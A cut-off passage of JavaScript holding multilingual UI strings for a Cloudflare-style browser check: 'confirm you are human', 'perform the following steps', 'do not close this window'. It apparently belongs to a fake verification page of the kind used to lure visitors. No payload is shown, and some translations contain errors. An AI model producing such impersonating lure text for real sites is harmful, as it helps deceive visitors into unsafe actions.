        perform_steps: {ru:'\u0412\u044b\u043f\u043e\u043b\u043d\u0438\u0442\u0435 \u0441\u043b\u0435\u0434\u0443\u044e\u0449\u0438\u0435 \u0434\u0435\u0439\u0441\u0442\u0432\u0438\u044f:',uk:'\u0412\u0438\u043a\u043e\u043d\u0430\u0439\u0442\u0435 \u043d\u0430\u0441\u0442\u0443\u043f\u043d\u0456 \u0434\u0456\u0457:',de:'F\xfchren Sie die folgenden Schritte aus:',fr:'Effectuez les \xe9tapes suivantes\u00a0:',es:'Realiza los siguientes pasos:',pt:'Execute os seguintes passos:',it:'Esegui i seguenti passaggi:',nl:'Voer de volgende stappen uit:',pl:'Wykonaj nast\u0119puj\u0105ce kroki:',cs:'Prove\u010fte n\xe1sleduj\xedc\xed kroky:',sk:'Vykonajte nasleduj\xface kroky:',hu:'Hajtsa v\xe9gre a k\xf6vetkez\u0151 l\xe9p\xe9seket:',ro:'Efectua\u021bi urm\u0103torii pa\u015fi:',bg:'\u0418\u0437\u043f\u044a\u043b\u043d\u0435\u0442\u0435 \u0441\u043b\u0435\u0434\u043d\u0438\u0442\u0435 \u0441\u0442\u044a\u043f\u043a\u0438:',sv:'Utf\xf6r f\xf6ljande steg:',da:'Udf\xf8r f\xf8lgende trin:',no:'Utf\xf8r f\xf8lgende trinn:',fi:'Suorita seuraavat vaiheet:',tr:'A\u015fa\u011f\u0131daki ad\u0131mlar\u0131 ger\xe7ekle\u015ftirin:',ar:'\u0627\u062a\u0628\u0639 \u0627\u0644\u062e\u0637\u0648\u0627\u062a \u0627\u0644\u062a\u0627\u0644\u064a\u0629:',zh:'\u6267\u884c\u4ee5\u4e0b\u6b65\u9aa4\uff1a',ja:'\u6b21\u306e\u624b\u9806\u3067\u64cd\u4f5c\u3057\u3066\u304f\u3060\u3055\u3044\uff1a',ko:'\ub2e4\uc74c \ub2e8\uacc4\ub97c \uc218\ud589\ud558\uc138\uc694:',hi:'\u0928\u093f\u092e\u094d\u0928\u0932\u093f\u0916\u093f\u0924 \u091a\u0930\u0923 \u0938\u0902\u092a\u0928\u094d\u0928 \u0915\u0930\u0947\u0902:',id:'Lakukan langkah-langkah berikut:',vi:'Th\u1ef1c hi\u1ec7n c\xe1c b\u01b0\u1edbc sau:',th:'\u0e17\u0e33\u0e15\u0e32\u0e21\u0e02\u0e31\u0e49\u0e19\u0e15\u0e2d\u0e19\u0e15\u0e48\u0e2d\u0e44\u0e1b\u0e19\u0e35\u0e49:',he:'\u05d1\u05e6\u05e2 \u05d0\u05ea \u05d4\u05e9\u05dc\u05d1\u05d9\u05dd \u05d4\u05d1\u05d0\u05d9\u05dd:',fa:'\u0645\u0631\u0627\u062d\u0644 \u0632\u06cc\u0631 \u0631\u0627 \u0627\u0646\u062c\u0627\u0645 \u062f\u0647\u06cc\u062f:',el:'Εκτελέστε τα παρακάτω βήματα:',ms:'Lakukan langkah-langkah berikut:',bs:'Slijedite sljedeće korake:',be:'Выканайце наступныя крокі:',mk:'Извршете ги следните чекори:',sl:'Izvedite naslednje korake:',sq:'Kryeni hapat e mëposhtëm:',is:'Framkvæmdu eftirfarandi skref:',ca:'Realitza els passos següents:',cy:'Cwblhewch y camau canlynol:',mt:'Wettaq il-passi li ġejjin:',af:'Voer die volgende stappe uit:',sw:'Fanya hatua zifuatazo:',tl:'Gawin ang mga sumusunod na hakbang:',bn:'নিম্নলিখিত পদক্ষেপগুলি সম্পাদন করুন:',ur:'نیچے دیے گئے اقدامات کریں:',ne:'तलका चरणहरू सम्पन्न गर्नुहोस्:',my:'အောက်ပါအဆင့်များ လုပ်ဆောင်ပါ:',kk:'Төмендегі қадамдарды орындаңыз:',az:'Aşağıdakı addımları yerinə getirin:',hy:'Կատարեք հետևյալ քայլերը.',ka:'შეასრულეთ შემდეგი ნაბიჯები:',uz:'Quyidagi qadamlarni bajaring:',mn:'Дараах алхамуудыг хийцгээнэ үү:'},
        confirm_human: {ru:'\u041f\u043e\u0434\u0442\u0432\u0435\u0440\u0434\u0438\u0442\u0435, \u0447\u0442\u043e \u0432\u044b \u0447\u0435\u043b\u043e\u0432\u0435\u043a',uk:'\u041f\u0456\u0434\u0442\u0432\u0435\u0440\u0434\u0456\u0442\u044c, \u0449\u043e \u0432\u0438 \u043b\u044e\u0434\u0438\u043d\u0430',de:'Best\xe4tigen Sie, dass Sie ein Mensch sind',fr:'Confirmez que vous \xeates humain',es:'Confirma que eres humano',pt:'Confirme que \xe9 humano',it:'Conferma di essere umano',nl:'Bevestig dat u een mens bent',pl:'Potwierd\u017a, \u017ce jeste\u015b cz\u0142owiekiem',cs:'Potvrdte, \u017ee jste \u010dlov\u011bk',sk:'Potvrdte, \u017ee ste \u010dlov\u011bk',hu:'Igazolja, hogy ember',ro:'Confirm\u0103 c\u0103 e\u015fti om',bg:'\u041f\u043e\u0442\u0432\u044a\u0440\u0434\u0435\u0442\u0435, \u0447\u0435 \u0441\u0442\u0435 \u0447\u043e\u0432\u0435\u043a',sv:'Bekr\xe4fta att du \xe4r m\xe4nniska',da:'Bekr\xe6ft, at du er et menneske',no:'Bekreft at du er et menneske',fi:'Vahvista olevasi ihminen',tr:'\u0130nsan oldu\u011funuzu onaylay\u0131n',ar:'\u0623\u0643\u062f \u0623\u0646\u0643 \u0625\u0646\u0633\u0627\u0646',zh:'\u8bf7\u786e\u8ba4\u60a8\u662f\u4eba\u7c7b',ja:'\u4eba\u9593\u3067\u3042\u308b\u3053\u3068\u3092\u78ba\u8a8d\u3057\u3066\u304f\u3060\u3055\u3044',ko:'\uc778\uc778\uc784\uc744 \ud655\uc778\ud558\uc138\uc694',hi:'\u092a\u0941\u0937\u094d\u091f\u093f \u0915\u0930\u0947\u0902 \u0915\u093f \u0906\u092a \u0907\u0928\u094d\u0938\u093e\u0928 \u0939\u0948\u0902',id:'Konfirmasi bahwa Anda manusia',vi:'X\xe1c nh\u1eadn b\u1ea1n l\xe0 con ng\u01b0\u1eddi',th:'\u0e22\u0e37\u0e19\u0e22\u0e31\u0e19\u0e27\u0e48\u0e32\u0e04\u0e38\u0e13\u0e40\u0e1b\u0e47\u0e19\u0e21\u0e19\u0e38\u0e29\u0e22\u0e4c',he:'\u05d0\u05e9\u05e8 \u05e9\u05d0\u05ea\u05d4 \u05d0\u05e0\u05d5\u05e9\u05d9',fa:'\u062a\u0623\u06cc\u06cc\u062f \u06a9\u0646\u06cc\u062f \u06a9\u0647 \u0627\u0646\u0633\u0627\u0646 \u0647\u0633\u062a\u06cc\u062f',el:'Επιβεβαιώστε ότι είστε άνθρωπος',ms:'Sahkan bahawa anda manusia',bs:'Potvrdite da ste čovjek',be:'Пацвердзіце, што вы чалавек',mk:'Потврдете дека сте човек',sl:'Potrdite, da ste človek',sq:'Konfirmoni që jeni njeri',is:'Staðfestu að þú sért maður',ca:'Confirmeu que sou humà',cy:'Cadarnhewch mai person ydych chi',mt:'Ikkonfirma li inti bniedem',af:'Bevestig dat u \'n mens is',sw:'Thibitisha kwamba wewe ni binadamu',tl:'Kumpirmahin na ikaw ay tao',bn:'নিশ্চিত করুন যে আপনি মানুষ',ur:'تصدیق کریں کہ آپ انسان ہیں',ne:'पुष्टि गर्नुहोस् कि तपाईं मानव हुनुहुन्छ',my:'သင်သည် လူတစ်ဦးဖြစ်ကြောင်း အတည်ပြုပါ',kk:'Адам екеніңізді растаңыз',az:'İnsan olduğunuzu təsdiqləyin',hy:'Հաստատեք, որ մարդ եք',ka:'დაადასტურეთ, რომ ადამიანი ბრძანდებით',uz:'Inson ekanligingizni tasdiqlang',mn:'Та хүн болохыгоо баталгаажуулна уу'},
        do_not_close: {ru:'\u041d\u0435 \u0437\u0430\u043a\u0440\u044b\u0432\u0430\u0439\u0442\u0435 \u044d\u0442\u043e \u043e\u043a\u043d\u043e',uk:'\u041d\u0435 \u0437\u0430\u043a\u0440\u0438\u0432\u0430\u0439\u0442\u0435 \u0446\u0435 \u0432\u0456\u043a\u043d\u043e',de:'Schlie\xdfen Sie dieses Fenster nicht',fr:'Ne fermez pas cette fen\xeatre',es:'No cierres esta ventana',pt:'N\xe3o feche esta janela',it:'Non chiudere questa finestra',nl:'Sluit dit venster niet',pl:'Nie zamykaj tego okna',cs:'Nezav\xedrejte toto okno',sk:'Nezatv\xe1rajte toto okno',hu:'Ne z\xe1rja be ezt az ablakot',ro:'Nu \xeenchide\u021bi aceast\u0103 fereastr\u0103',bg:'\u041d\u0435 \u0437\u0430\u0442\u0432\u0430\u0440\u044f\u0439\u0442\u0435 \u0442\u043e\u0437\u0438 \u043f\u0440\u043e\u0437\u043e\u0440\u0435\u0446',sv:'St\xe4ng inte det h\xe4r f\xf6nstret',da:'Luk ikke dette vindue',no:'Ikke lukk dette vinduet',fi:'\xe4l\xe4 sulje t\xe4t\xe4 ikkunaa',tr:'Bu pencereyi kapatmay\u0131n',ar:'\u0644\u0627 \u062a\u063a\u0644\u0642 \u0647\u0630\u0647 \u0627\u0644\u0646\u0627\u0641\u0630\u0629',zh:'\u4e0d\u8981\u5173\u95ed\u6b64\u7a97\u53e3',ja:'\u3053\u306e\u30a6\u30a3\u30f3\u30c9\u30a6\u3092\u9589\u3058\u306a\u3044\u3067\u304f\u3060\u3055\u3044',ko:'\uc774 \ucc3d\uc744 \ub2eb\uc9c0 \ub9c8\uc138\uc694',hi:'\u0907\u0938 \u0935\u093f\u0902\u0921\u094b \u0915\u094b \u092c\u0902\u0926 \u0928 \u0915\u0930\u0947\u0902',id:'Jangan tutup jendela ini',vi:'Kh\xf4ng \u0111\xf3ng c\u1eeda s\u1ed5 n\xe0y',th:'\u0e2d\u0e22\u0e48\u0e32\u0e1b\u0e34\u0e14\u0e2b\u0e19\u0e49\u0e32\u0e15\u0e48\u0e32\u0e07\u0e19\u0e35\u0e49',he:'\u05d0\u05dc \u05ea\u05e1\u05d2\u05d5\u05e8 \u05d7\u05dc\u05d5\u05df \u05d6\u05d4',fa:'\u0627\u06cc\u0646 \u067e\u0646\u062c\u0631\u0647 \u0631\u0627 \u0646\u0628\u0646\u062f\u06cc\u062f',el:'Μην κλείσετε αυτό το παράθυρο',ms:'Jangan tutup tetingkap ini',bs:'Nemojte zatvoriti ovaj prozor',be:'Не зачыняйце гэтае акно',mk:'Не затворајте го овој прозорец',sl:'Ne zapirajte tega okna',sq:'Mos e mbyllni këtë dritare',is:'Ekki loka þessum glugga',ca:'No tanqueu aquesta finestra',cy:'Peidiwch â chau\'r ffenestr hon',mt:'Tgħalaqx din it-tieqa',af:'Moenie hierdie venster toemaak nie',sw:'Usifunge dirisha hili',tl:'Huwag isara ang window na ito',bn:'এই উইন্ডোটি বন্ধ করবেন না',ur:'یہ ونڈو بند نہ کریں',ne:'यो विन्डो बन्द नगर्नुहोस्',my:'ဤဝင်းဒိုးကို မပိတ်ပါနှင့်',kk:'Бұл терезені жаппаңыз',az:'Bu pəncərəni bağlamayın',hy:'Մի փակեք այս պատուհանը',ka:'არ დახუროთ ეს ფანჯარა',uz:'Bu oynani yopmang',mn:'Энэ цонхыг хаахгүй байна уу'},
        cf_checking: {ru:'\u041f\u0440\u043e\u0432\u0435\u0440\u043a\u0430 \u0431\u0440\u0430\u0443\u0437\u0435\u0440\u0430 \u043f\u0435\u0440\u0435\u0434 \u0434\u043e\u0441\u0442\u0443\u043f\u043e\u043c \u043a',uk:'\u041f\u0435\u0440\u0435\u0432\u0456\u0440\u043a\u0430 \u0431\u0440\u0430\u0443\u0437\u0435\u0440\u0430 \u043f\u0435\u0440\u0435\u0434 \u0434\u043e\u0441\u0442\u0443\u043f\u043e\u043c \u0434\u043e',de:'\u00dcberpr\xfcfung Ihres Browsers vor dem Zugriff auf',fr:'V\xe9rification de votre navigateur avant d\u2019acc\xe9der \xe0',es:'Verificando tu navegador antes de acceder a',pt:'A verificar o seu browser antes de aceder a',it:'Verifica del browser prima di accedere a',nl:'Uw browser controleren voor toegang tot',pl:'Sprawdzanie przeglądarki przed dost\u0119pem do',cs:'Kontrola prohl\xeede\u010de p\u0159ed p\u0159\xedstupem na',sk:'Kontrola prehliada\u010da pred pr\xedstupom na',hu:'Bong\xe9sz\u0151 ellen\u0151rz\xe9se a hozz\xe1f\xe9r\xe9s el\u0151tt:',sv:'Kontrollerar webblas\u0158aren f\xf6re \xe5tkomst till',da:'Kontrollerer din browser f\xf8r adgang til',no:'Sjekker nettleseren f\xf8r tilgang til',fi:'Tarkistetaan selaimesi ennen kuin p\xe4\xe4set sivulle',tr:'Taray\u0131c\u0131n\u0131z kontrol ediliyor, eri\u015fmeden \xf6nce',ar:'\u062a\u062f\u0642\u06a9 \u0645\u062a\u0635\u0641\u062d\u0643 \u0642\u0628\u0644 \u0627\u0644\u0648\u0635\u0648\u0644 \u0625\u0644\u0649',zh:'\u6b63\u5728\u68c0\u67e5\u60a8\u7684\u6d4f\u89c8\u5668\uff0c\u8bf7\u7a0d\u5019\u518d\u8bbf\u95ee',ja:'\u30d6\u30e9\u30a6\u30b6\u3092\u78ba\u8a8d\u4e2d\u3067\u3059\u3002\u3057\u3070\u3089\u304f\u304a\u5f85\u3061\u304f\u3060\u3055\u3044',ko:'\ube0c\ub77c\uc6b0\uc800\ub97c \ud655\uc778 \uc911\uc785\ub2c8\ub2e4',hi:'\u0906\u092a\u0915\u093e \u092c\u094d\u0930\u093e\u0909\u0938\u0930 \u091c\u093e\u0901\u091a \u0915\u0940 \u091c\u093e \u0930\u0939\u0940 \u0939\u0948',id:'Memeriksa browser Anda sebelum mengakses',vi:'\u0110ang ki\u1ec3m tra tr\xecnh duy\u1ec7t tr\u01b0\u1edbc khi truy c\u1eadp',th:'\u0e01\u0e33\u0e25\u0e31\u0e07\u0e15\u0e23\u0e27\u0e08\u0e2a\u0e2d\u0e1a\u0e40\u0e1a\u0e23\u0e32\u0e27\u0e4c\u0e40\u0e0b\u0e2d\u0e23\u0e4c\u0e02\u0e2d\u0e07\u0e04\u0e38\u0e13\u0e01\u0e48\u0e2d\u0e19\u0e40\u0e02\u0e49\u0e32\u0e16\u0e36\u0e07',he:'\u05d1\u05d5\u05d3\u05e7 \u05d0\u05ea \u05d4\u05d3\u05e4\u05d3\u05e4\u05df \u05e9\u05dc\u05da \u05dc\u05e4\u05e0\u05d9 \u05d4\u05d2\u05d9\u05e9\u05d4 \u05dc',fa:'\u0645\u0631\u0648\u0631\u06af\u0631 \u0634\u0645\u0627 \u0642\u0628\u0644 \u0627\u0632 \u062f\u0633\u062a\u0631\u0633\u06cc \u0628\u0647 \u062a\u06cc\u0627\u0631 \u0628\u0631\u0631\u0633\u06cc \u0645\u06cc\u0634\u0648\u062f',el:'Έλεγχος προγράμματος περιήγησης πριν από την πρόσβαση στο',ms:'Menyemak pelayar anda sebelum mengakses',bs:'Provjera preglednika prije pristupa',be:'Праверка браўзера перад доступам да',mk:'Проверка на прелистувачот пред пристап до',sl:'Preverjanje brskalnika pred dostopom do',sq:'Duke kontrolluar shfletuesin tuaj para hyrjes',is:'Athuga vafra þinn áður en farið er inn á',ca:'Comprovant el vostre navegador abans d\'accedir a',cy:'Gwirio eich porwr cyn cyrchu',mt:'Qed jivverifika l-brawżer tiegħek qabel ma jidħol',af:'Besig om u blaaier na te gaan voor toegang tot',sw:'Inakagua kivinjari chako kabla ya kufikia',tl:'Sinusuri ang iyong browser bago mag-access ng',bn:'অ্যাক্সেস করার আগে আপনার ব্রাউজার পরীক্ষা করা হচ্ছে',ur:'تک رسائی سے پہلے آپ کا براؤزر چیک کیا جا رہا ہے',ne:'पहुँच गर्नु अघि तपाईंको ब्राउजर जाँच गर्दैछ',my:'ဝင်ရောက်မှုမပြုမီ သင်၏ဘရောင်ဇာကို စစ်ဆေးနေသည်',kk:'Кіруден бұрын шолғышты тексеру',az:'Daxil olmadan öncə brauzeri yoxlanılır',hy:'Դիտարկիչի ստուգում մուտք գործելուց առաջ',ka:'ბრაუზერის შემოწმება წვდომამდე',uz:'Kirishdan oldin brauzeringiz tekshirilmoqda',mn:'Хандахаас өмнө таны хөтчийг шалгаж байна'},
        cf_automatic: {ru:'\u042d\u0442\u043e\u0442 \u043f\u0440\u043e\u0446\u0435\u0441\u0441 \u0430\u0432\u0442\u043e\u043c\u0430\u0442\u0438\u0447\u0435\u0441\u043a\u0438\u0439. \u0412\u0430\u0448 \u0431\u0440\u0430\u0443\u0437\u0435\u0440 \u0431\u0443\u0434\u0435\u0442 \u043f\u0435\u0440\u0435\u043d\u0430\u043f\u0440\u0430\u0432\u043b\u0435\u043d \u043d\u0430 \u0437\u0430\u043f\u0440\u0430\u0448\u0438\u0432\u0430\u0435\u043c\u044b\u0439 \u0441\u0430\u0439\u0442 \u0432 \u0441\u043a\u043e\u0440\u0435\u043c \u0432\u0440\u0435\u043c\u0435\u043d\u0438.',uk:'\u0426\u0435\u0439 \u043f\u0440\u043e\u0446\u0435\u0441 \u0430\u0432\u0442\u043e\u043c\u0430\u0442\u0438\u0447\u043d\u0438\u0439. \u0412\u0430\u0448 \u0431\u0440\u0430\u0443\u0437\u0435\u0440 \u0431\u0443\u0434\u0435 \u043f\u0435\u0440\u0435\u043d\u0430\u043f\u0440\u0430\u0432\u043b\u0435\u043d\u0438\u0439 \u043d\u0430 \u0437\u0430\u043f\u0438\u0442\u0443\u0432\u0430\u043d\u0438\u0439 \u0437\u043c\u0456\u0441\u0442 \u0432 \u043d\u0430\u0439\u0431\u043b\u0438\u0436\u0447\u043e\u043c\u0443 \u0447\u0430\u0441\u0456.',de:'Dieser Vorgang erfolgt automatisch. Ihr Browser wird in K\xfcrze zum angeforderten Inhalt weitergeleitet.',fr:'Ce processus est automatique. Votre navigateur sera redirig\xe9 vers le contenu demand\xe9 sous peu.',es:'Este proceso es autom\xe1tico. Tu navegador ser\xe1 redirigido al contenido solicitado en breve.',pt:'Este processo \xe9 autom\xe1tico. O seu navegador ser\xe1 redirecionado para o conte\xfado solicitado em breve.',it:'Questo processo \xe8 automatico. Il tuo browser verr\xe0 reindirizzato al contenuto richiesto a breve.',nl:'Dit proces verloopt automatisch. Uw browser wordt binnenkort doorgestuurd naar de gevraagde inhoud.',pl:'Ten proces jest automatyczny. Twoja przegl\u0105darka zostanie wkr\xf3tce przekierowana do \u017c\u0105danej tre\u015bci.',cs:'Tento proces prob\xedh\xe1 automaticky. V\xe1\u0161 prohl\xede\u010de\u010d bude brzy p\u0159esm\u011brov\xe1n na po\u017eadovan\xfd obsah.',sv:'Den h\xe4r processen sker automatiskt. Din webblas\u0158are omdirigeras snart till det beg\xe4rda inneh\xe5llet.',da:'Denne proces er automatisk. Din browser omdirigeres snart til det \xf8nskede indhold.',no:'Denne prosessen er automatisk. Nettleseren din vil snart bli omdirigert til det bel\xf8ste innholdet.',fi:'T\xe4m\xe4 prosessi on automaattinen. Selaimesi ohjataan pian pyydettyyn sis\xe4lt\xf6\xf6n.',tr:'Bu i\u015flem otomatiktir. Taray\u0131c\u0131n\u0131z k\u0131sa s\xfcre i\xe7inde istenen i\xe7eri\u011fe y\xf6nlendirilecektir.',ar:'\u0647\u0630\u0647 \u0627\u0644\u0639\u0645\u0644\u064a\u0629 \u062a\u0644\u0642\u0627\u0626\u064a\u0629. \u0633\u064a\u062a\u0645 \u062a\u062d\u0648\u064a\u0644 \u0645\u062a\u0635\u0641\u062d\u0643 \u0625\u0644\u0649 \u0627\u0644\u0645\u062d\u062a\u0648\u0649 \u0627\u0644\u0645\u0637\u0644\u0648\u0628 \u0642\u0631\u064a\u0628\u0627\u064b.',zh:'\u6b64\u8fc7\u7a0b\u662f\u81ea\u52a8\u7684\u3002\u60a8\u7684\u6d4f\u89c8\u5668\u5c06\u5f88\u5feb\u88ab\u91cd\u5b9a\u5411\u5230\u60a8\u8bf7\u6c42\u7684\u5185\u5bb9\u3002',ja:'\u3053\u306e\u30d7\u30ed\u30bb\u30b9\u306f\u81ea\u52d5\u3067\u3059\u3002\u8981\u6c42\u3057\u305f\u30b3\u30f3\u30c6\u30f3\u30c4\u306b\u30ea\u30c0\u30a4\u30ec\u30af\u30c8\u3055\u308c\u307e\u3059\u3002',ko:'\uc774 \uacfc\uc815\uc740 \uc790\ub3d9\uc785\ub2c8\ub2e4. \ube0c\ub77c\uc6b0\uc800\uac00 \uc6d0\ud558\ub294 \ucf58\ud150\uce20\ub85c \uacf5\uc9c0\ub9ac\ub420 \uac83\uc785\ub2c8\ub2e4.',hi:'\u092f\u0939 \u092a\u094d\u0930\u0915\u094d\u0930\u093f\u092f\u093e \u0938\u094d\u0935\u091a\u093e\u0932\u093f\u0924 \u0939\u0948\u0964 \u0906\u092a\u0915\u093e \u092c\u094d\u0930\u093e\u0909\u0938\u0930 \u091c\u0932\u094d\u0926 \u0939\u0940 \u0905\u0928\u0941\u0930\u094b\u0927\u093f\u0924 \u0938\u093e\u092e\u0917\u094d\u0930\u0940 \u092a\u0930 \u0930\u0940\u0921\u093e\u092f\u0930\u0947\u0915\u094d\u091f \u0939\u094b \u091c\u093e\u090f\u0917\u093e\u0964',id:'Proses ini otomatis. Browser Anda akan segera diarahkan ke konten yang diminta.',vi:'Qu\xe1 tr\xecnh n\xe0y l\xe0 t\u1ef1 \u0111\u1ed9ng. Tr\xecnh duy\u1ec7t c\u1ee7a b\u1ea1n s\u1ebd s\u1edbm \u0111\u01b0\u1ee3c chuy\u1ec3n h\u01b0\u1edbng.',th:'\u0e01\u0e23\u0e30\u0e1a\u0e27\u0e19\u0e01\u0e32\u0e23\u0e19\u0e35\u0e49\u0e17\u0e33\u0e07\u0e32\u0e19\u0e42\u0e14\u0e22\u0e2d\u0e31\u0e15\u0e42\u0e19\u0e21\u0e31\u0e15\u0e34 \u0e40\u0e1a\u0e23\u0e32\u0e27\u0e40\u0e0b\u0e2d\u0e23\u0e4c\u0e08\u0e30\u0e40\u0e1b\u0e25\u0e35\u0e48\u0e22\u0e19\u0e40\u0e2a\u0e49\u0e19\u0e17\u0e32\u0e07\u0e43\u0e19\u0e44\u0e21\u0e48\u0e0a\u0e49\u0e32.',he:'\u05ea\u05d4\u05dc\u05d9\u05da \u05d6\u05d4 \u05d0\u05d5\u05d8\u05d5\u05de\u05d8\u05d9. \u05d4\u05d3\u05e4\u05d3\u05e4\u05df \u05e9\u05dc\u05da \u05d9\u05d5\u05e4\u05e0\u05d4 \u05d1\u05e7\u05e8\u05d5\u05d1 \u05dc\u05ea\u05d5\u05db\u05df \u05d4\u05de\u05d1\u05d5\u05e7\u05e9.',fa:'\u0627\u06cc\u0646 \u0641\u0631\u0622\u06cc\u0646\u062f \u062e\u0648\u062f\u06a9\u0627\u0631 \u0627\u0633\u062a. \u0645\u0631\u0648\u0631\u06af\u0631 \u0634\u0645\u0627 \u0628\u0647 \u0632\u0648\u062f\u06cc \u0628\u0647 \u0645\u062d\u062a\u0648\u0627 \u062f\u0631\u062e\u0648\u0627\u0633\u062a\u06cc \u0647\u062f\u0627\u06cc\u062a \u062e\u0648\u0627\u0647\u062f \u0634\u062f.',el:'Αυτή η διαδικασία είναι αυτόματη. Το πρόγραμμα περιήγησής σας θα ανακατευθυνθεί σύντομα.',ms:'Proses ini automatik. Pelayar anda akan dialihkan ke kandungan yang diminta.',bs:'Ovaj proces je automatski. Vaš preglednik će uskoro biti preusmjeren.',be:'Гэты працэс аўтаматычны. Ваш браўзер хутка будзе перанакіраваны.',mk:'Овој процес е автоматски. Вашиот прелистувач наскоро ќе биде пренасочен.',sl:'Ta postopek je samodejn. Vaš brskalnik bo kmalu preusmerjen.',sq:'Ky proces është automatik. Shfletuesi juaj do të ridrejtohet së shpejti.',is:'Þetta ferli er sjálfvirkt. Vafrinn þinn verður beint áfram fljótlega.',ca:'Aquest procés és automàtic. El vostre navegador serà redirigit aviat.',cy:'Mae\'r broses hon yn awtomatig. Bydd eich porwr yn cael ei ailgyfeirio cyn hir.',mt:'Dan il-proċess huwa awtomatiku. Il-brawżer tiegħek se jiġi redirett breve.',af:'Hierdie proses is outomaties. U blaaier sal binnekort herlei word.',sw:'Mchakato huu ni wa kiotomatiki. Kivinjari chako kitaelekezwa upya hivi karibuni.',tl:'Awtomatiko ang prosesong ito. Ang iyong browser ay ire-redirect na sa ilang sandali.',bn:'এই প্রক্রিয়াটি স্বয়ংক্রিয়। আপনার ব্রাউজার শীঘ্রই পুনঃনির্দেশিত হবে।',ur:'یہ عمل خودکار ہے۔ آپ کا براؤزر جلد ہی ری ڈائریکٹ ہو جائے گا۔',ne:'यो प्रक्रिया स्वचालित छ। तपाईंको ब्राउजर चाँडै रिडाइरेक्ट हुनेछ।',my:'ဤလုပ်ငန်းစဉ်သည် အလိုအလျောက်ဖြစ်သည်။ သင်၏ဘရောင်ဇာ မကြာမီ ပြောင်းလဲမည်။',kk:'Бұл процесс автоматты. Шолғышыңыз жақын арада бағытталады.',az:'Bu proses avtomatikdir. Brauzerin tezliklə yönləndiriləcək.',hy:'Այս գործընթացն ավտոմատ է: Ձեր դիտարկիչը շուտով կհղվի:',ka:'ეს პროცესი ავტომატურია. თქვენი ბრაუზერი მალე გადამისამართდება.',uz:'Bu jarayon avtomatik. Brauzeringiz tez orada yo\'naltiriladi.',mn:'Энэ процесс автоматаар явагдана. Таны хөтч удахгүй дахин чиглүүлэгдэнэ.'},
        cf_verify_action: {ru:'\u0414\u043b\u044f \u043f\u0440\u043e\u0434\u043e\u043b\u0436\u0435\u043d\u0438\u044f \u043f\u043e\u0434\u0442\u0432\u0435\u0440\u0434\u0438\u0442\u0435, \u0447\u0442\u043e \u0432\u044b \u0447\u0435\u043b\u043e\u0432\u0435\u043a.',uk:'\u0429\u043e\u0431 \u043f\u0440\u043e\u0434\u043e\u0432\u0436\u0438\u0442\u0438, \u043f\u0456\u0434\u0442\u0432\u0435\u0440\u0434\u0456\u0442\u044c, \u0449\u043e \u0432\u0438 \u043b\u044e\u0434\u0438\u043d\u0430.',de:'Verifizieren Sie, dass Sie ein Mensch sind, um fortzufahren.',fr:'V\xe9rifiez que vous \xeates humain pour continuer.',es:'Verifica que eres humano completando la acci\xf3n a continuaci\xf3n.',pt:'Verifique que \xe9 humano completando a a\xe7\xe3o abaixo.',it:'Verifica di essere umano completando l\u2019azione di seguito.',nl:'Bevestig dat u een mens bent door de onderstaande actie uit te voeren.',pl:'Zweryfikuj, \u017ce jeste\u015b cz\u0142owiekiem, wykonuj\u0105c poni\u017csz\u0105 czynno\u015b\u0107.',cs:'Ov\u011b\u0159te, \u017ee jste \u010dlov\u011bk, dokon\u010den\xedm n\xed\u017ee uveden\xe9 akce.',sv:'Verifiera att du \xe4r m\xe4nniska genom att genomf\xf6ra \xe5tg\xe4rden nedan.',da:'Bekr\xe6ft, at du er et menneske, ved at udf\xf8re handlingen nedenfor.',no:'Bekreft at du er et menneske ved \xe5 fullf\xf8re handlingen nedenfor.',fi:'Vahvista olevasi ihminen suorittamalla alla oleva toimenpide.',tr:'A\u015fa\u011f\u0131daki eylemi tamamlayarak insan oldu\u011funuzu do\u011frulay\u0131n.',ar:'\u062a\u062d\u0642\u0642 \u0645\u0646 \u0623\u0646\u0643 \u0625\u0646\u0633\u0627\u0646 \u0628\u0625\u062a\u0645\u0627\u0645 \u0627\u0644\u0625\u062c\u0631\u0627\u0621 \u0623\u062f\u0646\u0627\u0647.',zh:'\u901a\u8fc7\u5b8c\u6210\u4e0b\u9762\u7684\u64cd\u4f5c\u6765\u9a8c\u8bc1\u60a8\u662f\u4eba\u7c7b\u3002',ja:'\u4ee5\u4e0b\u306e\u64cd\u4f5c\u3092\u5b8c\u4e86\u3057\u3066\u4eba\u9593\u3067\u3042\u308b\u3053\u3068\u3092\u8a3c\u660e\u3057\u3066\u304f\u3060\u3055\u3044\u3002',ko:'\uc544\ub798 \uc791\uc5c5\uc744 \uc644\ub8cc\ud558\uc5ec \uc778\uc778\uc784\uc744 \ud655\uc778\ud558\uc138\uc694.',hi:'\u0928\u0940\u091a\u0947 \u0926\u093f\u092f\u093e \u0917\u092f\u093e \u0915\u093e\u0930\u094d\u092f \u092a\u0942\u0930\u093e \u0915\u0930\u0915\u0947 \u092a\u0941\u0937\u094d\u091f\u093f \u0915\u0930\u0947\u0902 \u0915\u093f \u0906\u092a \u0907\u0928\u094d\u0938\u093e\u0928 \u0939\u0948\u0902\u0964',id:'Verifikasi bahwa Anda manusia dengan menyelesaikan tindakan di bawah ini.',vi:'X\xe1c minh b\u1ea1n l\xe0 con ng\u01b0\u1eddi b\u1eb1ng c\xe1ch ho\xe0n th\xe0nh h\xe0nh \u0111\u1ed9ng b\xean d\u01b0\u1edbi.',th:'\u0e22\u0e37\u0e19\u0e22\u0e31\u0e19\u0e27\u0e48\u0e32\u0e04\u0e38\u0e13\u0e40\u0e1b\u0e47\u0e19\u0e21\u0e19\u0e38\u0e29\u0e22\u0e4c\u0e42\u0e14\u0e22\u0e17\u0e33\u0e15\u0e32\u0e21\u0e02\u0e31\u0e49\u0e19\u0e15\u0e2d\u0e19\u0e14\u0e49\u0e32\u0e19\u0e25\u0e48\u0e32\u0e07',he:'\u05d0\u05de\u05ea \u05e9\u05d0\u05ea\u05d4 \u05d0\u05e0\u05d5\u05e9\u05d9 \u05e2\u05dc \u05d9\u05d3\u05d9 \u05d1\u05d9\u05e6\u05d5\u05e2 \u05d4\u05e4\u05e2\u05d5\u05dc\u05d4 \u05d4\u05d1\u05d0\u05d4.',fa:'\u0628\u0627 \u0627\u0646\u062c\u0627\u0645 \u0639\u0645\u0644\u06cc\u0627\u062a \u0632\u06cc\u0631 \u062a\u0623\u06cc\u06cc\u062f \u06a9\u0646\u06cc\u062f \u06a9\u0647 \u0627\u0646\u0633\u0627\u0646 \u0647\u0633\u062a\u06cc\u062f.',el:'Επαληθεύστε ότι είστε άνθρωπος ολοκληρώνοντας την παρακάτω ενέργεια.',ms:'Sahkan bahawa anda 